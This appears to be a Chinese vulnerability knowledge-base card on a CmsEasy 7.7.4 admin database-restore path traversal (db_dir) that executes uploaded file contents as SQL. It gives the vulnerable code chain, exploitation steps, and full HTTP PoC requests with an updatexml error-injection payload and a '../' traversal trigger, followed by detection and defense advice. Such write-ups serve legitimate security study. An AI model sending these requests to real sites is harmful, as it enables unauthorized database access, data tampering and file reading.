---
id: web-generic-sqli-cmseasy-dorestore-upload-sql-file-execution
title: CmsEasy 7.7.4 后台数据库恢复 db_dir 路径穿越：上传文件内容当 SQL 脚本执行（updatexml 报错注入/任意文件读取）
type: scenario
domain: web
path: web/generic/sqli
technique: cmseasy-dorestore-dbdir-traversal-sql-file-exec
tags:
- php
- cmseasy
- cms
- sqli
- arbitrary-file-read
- path-traversal
- second-order
- backend
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V870
  verified_at: '2026-11-16T18:27:56+08:00'
  notes: 已对照原文图01-09核对：db_dir 拼 ROOT/data/backup-data 未过滤 ../、restoreTables file_get_contents+preg_split 后逐条 mysqli->query、query 失败 halt 会中止后续文件；图08 上传 min.jpg 内容为 updatexml SQL、图09 db_dir=../../upload/images/202110 触发回显 XPATH syntax error '~root@localhost~'。修正图号引用（上传请求为图08）。未验证点：原文未给受影响版本区间，7.7.4 为环境版本。
url: /docs/web/generic/sqli/web-generic-sqli-cmseasy-dorestore-upload-sql-file-execution/
draft: false
kb_aliases:
- CmsEasy 数据库恢复注入
- dorestore db_dir 穿越
- restoreTables 文件当 SQL
- 上传文件执行 SQL
- CmsEasy 报错注入
- data/backup-data 路径穿越
---

## 一句话结论

CmsEasy 7.7.4 后台「数据库恢复」把 GET 参数 `db_dir` 直接拼到 `ROOT/data/backup-data/` 后面，未过滤 `../`；`restoreTables()` 会对扫描到的每个文件 `file_get_contents` 后按分号/换行切分成 SQL 语句并逐条 `mysqli->query()` 执行。攻击者先把含 SQL 语句的文件通过图片上传接口传进 `/upload/images/<yyyymm>/`，再用 `db_dir=../../upload/images/<yyyymm>` 穿越过去，上传文件内容就被当作 SQL 脚本执行——原文用 `select updatexml(1,concat(0x7e,user(),0x7e),1)` 报错回显 `root@localhost`，同一入口也可读取/执行任意目录内文件。

## 原理

- **入口**：`lib/admin/database_admin.php` 的 `dorestore_action()`：
  `$dir = ROOT.'/data/backup-data/'.front::get('db_dir');`
  `if(is_dir($dir)){ $db_files=front::scan($dir); foreach($db_files as $db_file){ if(!preg_match('/^\./',$db_file)) tdatabase::getInstance()->restoreTables($dir.'/'.$db_file); } }`
  `db_dir` 来自 GET，没有 `realpath` 包含校验或 `..` 过滤，因此可指向站点任意目录（原文指向上传目录）。
- **文件内容 → SQL**：`lib/table/tdatabase.php` 的 `restoreTables($file)` 中 `$sqlquery = file_get_contents($file);`，做 `str_replace("\r","")` 与把 `cmseasy_` 替换成当前表前缀后，`preg_split('/(;--)+|[\t]{0,}\n/', $sqlquery)` 切分为多条语句，`trim` 后逐条调用 `$this->query($q)`。
- **执行链**：`lib/inc/table.php` 的 `query($sql)` → `$this->db->query($sql)` → `lib/inc/dbmysqli.php` 的 `query($sql)` → `$this->mysqli->query($sql)`（`$this->mysqli` 是 `new mysqli(...)` 实例）。全程没有语句白名单、没有只读限制，文件内容即 SQL。
- **为什么需要上传配合**：`db_dir` 指向的目录必须有可读文件，攻击者通过 CMS 的图片上传接口上传内容可控的文件（服务端只当图片存，不校验内容），文件落在 `upload/images/<yyyymm>/<时间戳>.jpg`，再用相对路径穿越到该目录。
- **为什么要求上传文件是目录内第一个文件**：`restoreTables` 对目录内每个文件依次执行，若排在前面的普通图片/文本被当 SQL 执行失败，`dbmysqli::query()` 会 `halt()` 中止整个恢复流程，后面的恶意文件不会被执行。原文通过把「静态文件目录」设为 `/` 并保存，使上传落到指定的 `/upload/images/<yyyymm>/` 且成为目录内第一个文件，保证恶意 SQL 最先执行。
- **报错注入**：`updatexml(1,concat(0x7e,user(),0x7e),1)` 触发 XPath 语法错误，MySQL 把 `~root@localhost~` 拼进错误信息返回，页面（`查询失败` 分支）直接回显，从而在无法正常回显 UNION 的场景下取数据；同一执行点在 `mysqli->query` 失败时会把出错 SQL 一并打印，也可作为文件读取/目录探测的侧信道。

## 触发条件

- 已取得 CmsEasy 后台管理员会话（数据库恢复功能在后台）。
- 存在可上传内容可控文件的入口（原文为 `tool&act=uploadimage3` 图片上传，仅按扩展名/类型处理，不校验内容），且上传目录可写、文件名可预测或在响应中返回。
- `db_dir` 可穿越到上传目录；上传文件需是目标目录内排序第一个文件（或前面文件都能被当作合法 SQL 执行）。
- 数据库账号有对应 SQL 执行权限；目标未禁用 `updatexml` 等信息函数（MySQL 5.7 默认可用）。

## 利用步骤

1. 后台「设置 → 静态 → 动态设置」，把「存放目录」设为 `/` 并保存（使上传路径固定为 `/upload/images/<yyyymm>/`，保证后续文件排在目录首位）。
2. 用图片上传接口上传一个文件，Burp 抓包把文件内容改为 SQL 语句（文件名保持 `min.jpg`、Content-Type 保持 `image/jpeg`）：
   `select updatexml(1,concat(0x7e,user(),0x7e),1)`
   响应返回文件路径，如 `/upload/images/202110/1635512831979.jpg`。
3. 触发恢复：
   `GET /index.php?case=database&act=dorestore&admin_dir=admin&db_dir=../../upload/images/202110`
4. 页面「查询失败」分支回显：
   `select updatexml(1,concat(0x7e,user(),0x7e),1)` / `XPATH syntax error: '~root@localhost~'`，证明上传文件内容被执行。

## PoC

上传请求（原文 Burp，字段名按抓包）：

```http
POST /index.php?case=tool&act=uploadimage3 HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary...

------WebKitFormBoundary...
Content-Disposition: form-data; name="file_onerror_pic"; filename="min.jpg"
Content-Type: image/jpeg

select updatexml(1,concat(0x7e,user(),0x7e),1)
------WebKitFormBoundary...
Content-Disposition: form-data; name="file_id"

0
------WebKitFormBoundary...--
```

触发请求：

```http
GET /index.php?case=database&act=dorestore&admin_dir=admin&db_dir=../../upload/images/202110 HTTP/1.1
Host: target
Cookie: PHPSESSID=<管理员会话>; login_username=admin; login_password=<hash>
```

回显 `XPATH syntax error: '~root@localhost~'`。

## 变体与关联

- 同一 `db_dir` 穿越也可直接指向站点其他目录读取文件内容（文件被当 SQL 解析，解析失败的 SQL 会随 `halt` 回显），或执行 `DROP/UPDATE/INSERT` 等任意语句（语句按 `;--`/换行切分）。
- 与既有 CmsEasy `crossall&act=execsql` 加密 SQL 注入卡不同：那条是前台接口直接执行加密 SQL；本卡是后台备份恢复把「上传文件」当 SQL 脚本执行的二阶链，入口、前置条件与数据来源均不同。
- 同类模式：其他 CMS 的「数据库备份/恢复」功能若允许用户指定目录或上传备份文件，也可能形成「文件内容即 SQL」的执行点。

## 检测与防御

- `db_dir` 使用白名单/枚举值（只允许备份目录下的目录名），拼路径后 `realpath()` 校验必须位于 `data/backup-data/` 内，过滤 `..` 与绝对路径。
- 恢复只允许读取固定后缀（如 `.sql`）且校验备份文件头/结构，不执行上传目录内的文件；数据库连接用只具备导入权限的受限账号。
- 检测：后台 `database&act=dorestore` 请求的 `db_dir` 含 `../` 或指向 `upload/`；`data/backup-data` 之外目录被扫描；页面出现 `XPATH syntax error`/`查询失败` 与异常 SQL 回显。

## 参考验证要点

- 原文图 01：`dorestore_action()` 的 `$dir=ROOT.'/data/backup-data/'.front::get('db_dir')` 与 `restoreTables($dir.'/'.$db_file)`。
- 原文图 02：`restoreTables()` 的 `file_get_contents`、前缀替换、`preg_split` 与逐条 `query`。
- 原文图 03/04/05：`query` 逐层到 `mysqli->query($sql)`，`mysqli` 为 `new mysqli` 实例。
- 原文图 06/07：后台静态/动态设置把「存放目录」设为 `/`；图 08：图片上传请求内容改为 `select updatexml(...)`。
- 原文图 09：`db_dir=../../upload/images/202110` 触发后回显 `XPATH syntax error: '~root@localhost~'`。
- 原文环境 CmsEasy 7.7.4 / PHP 7.3.4；原文未给出明确受影响版本区间，未填 affected_versions。
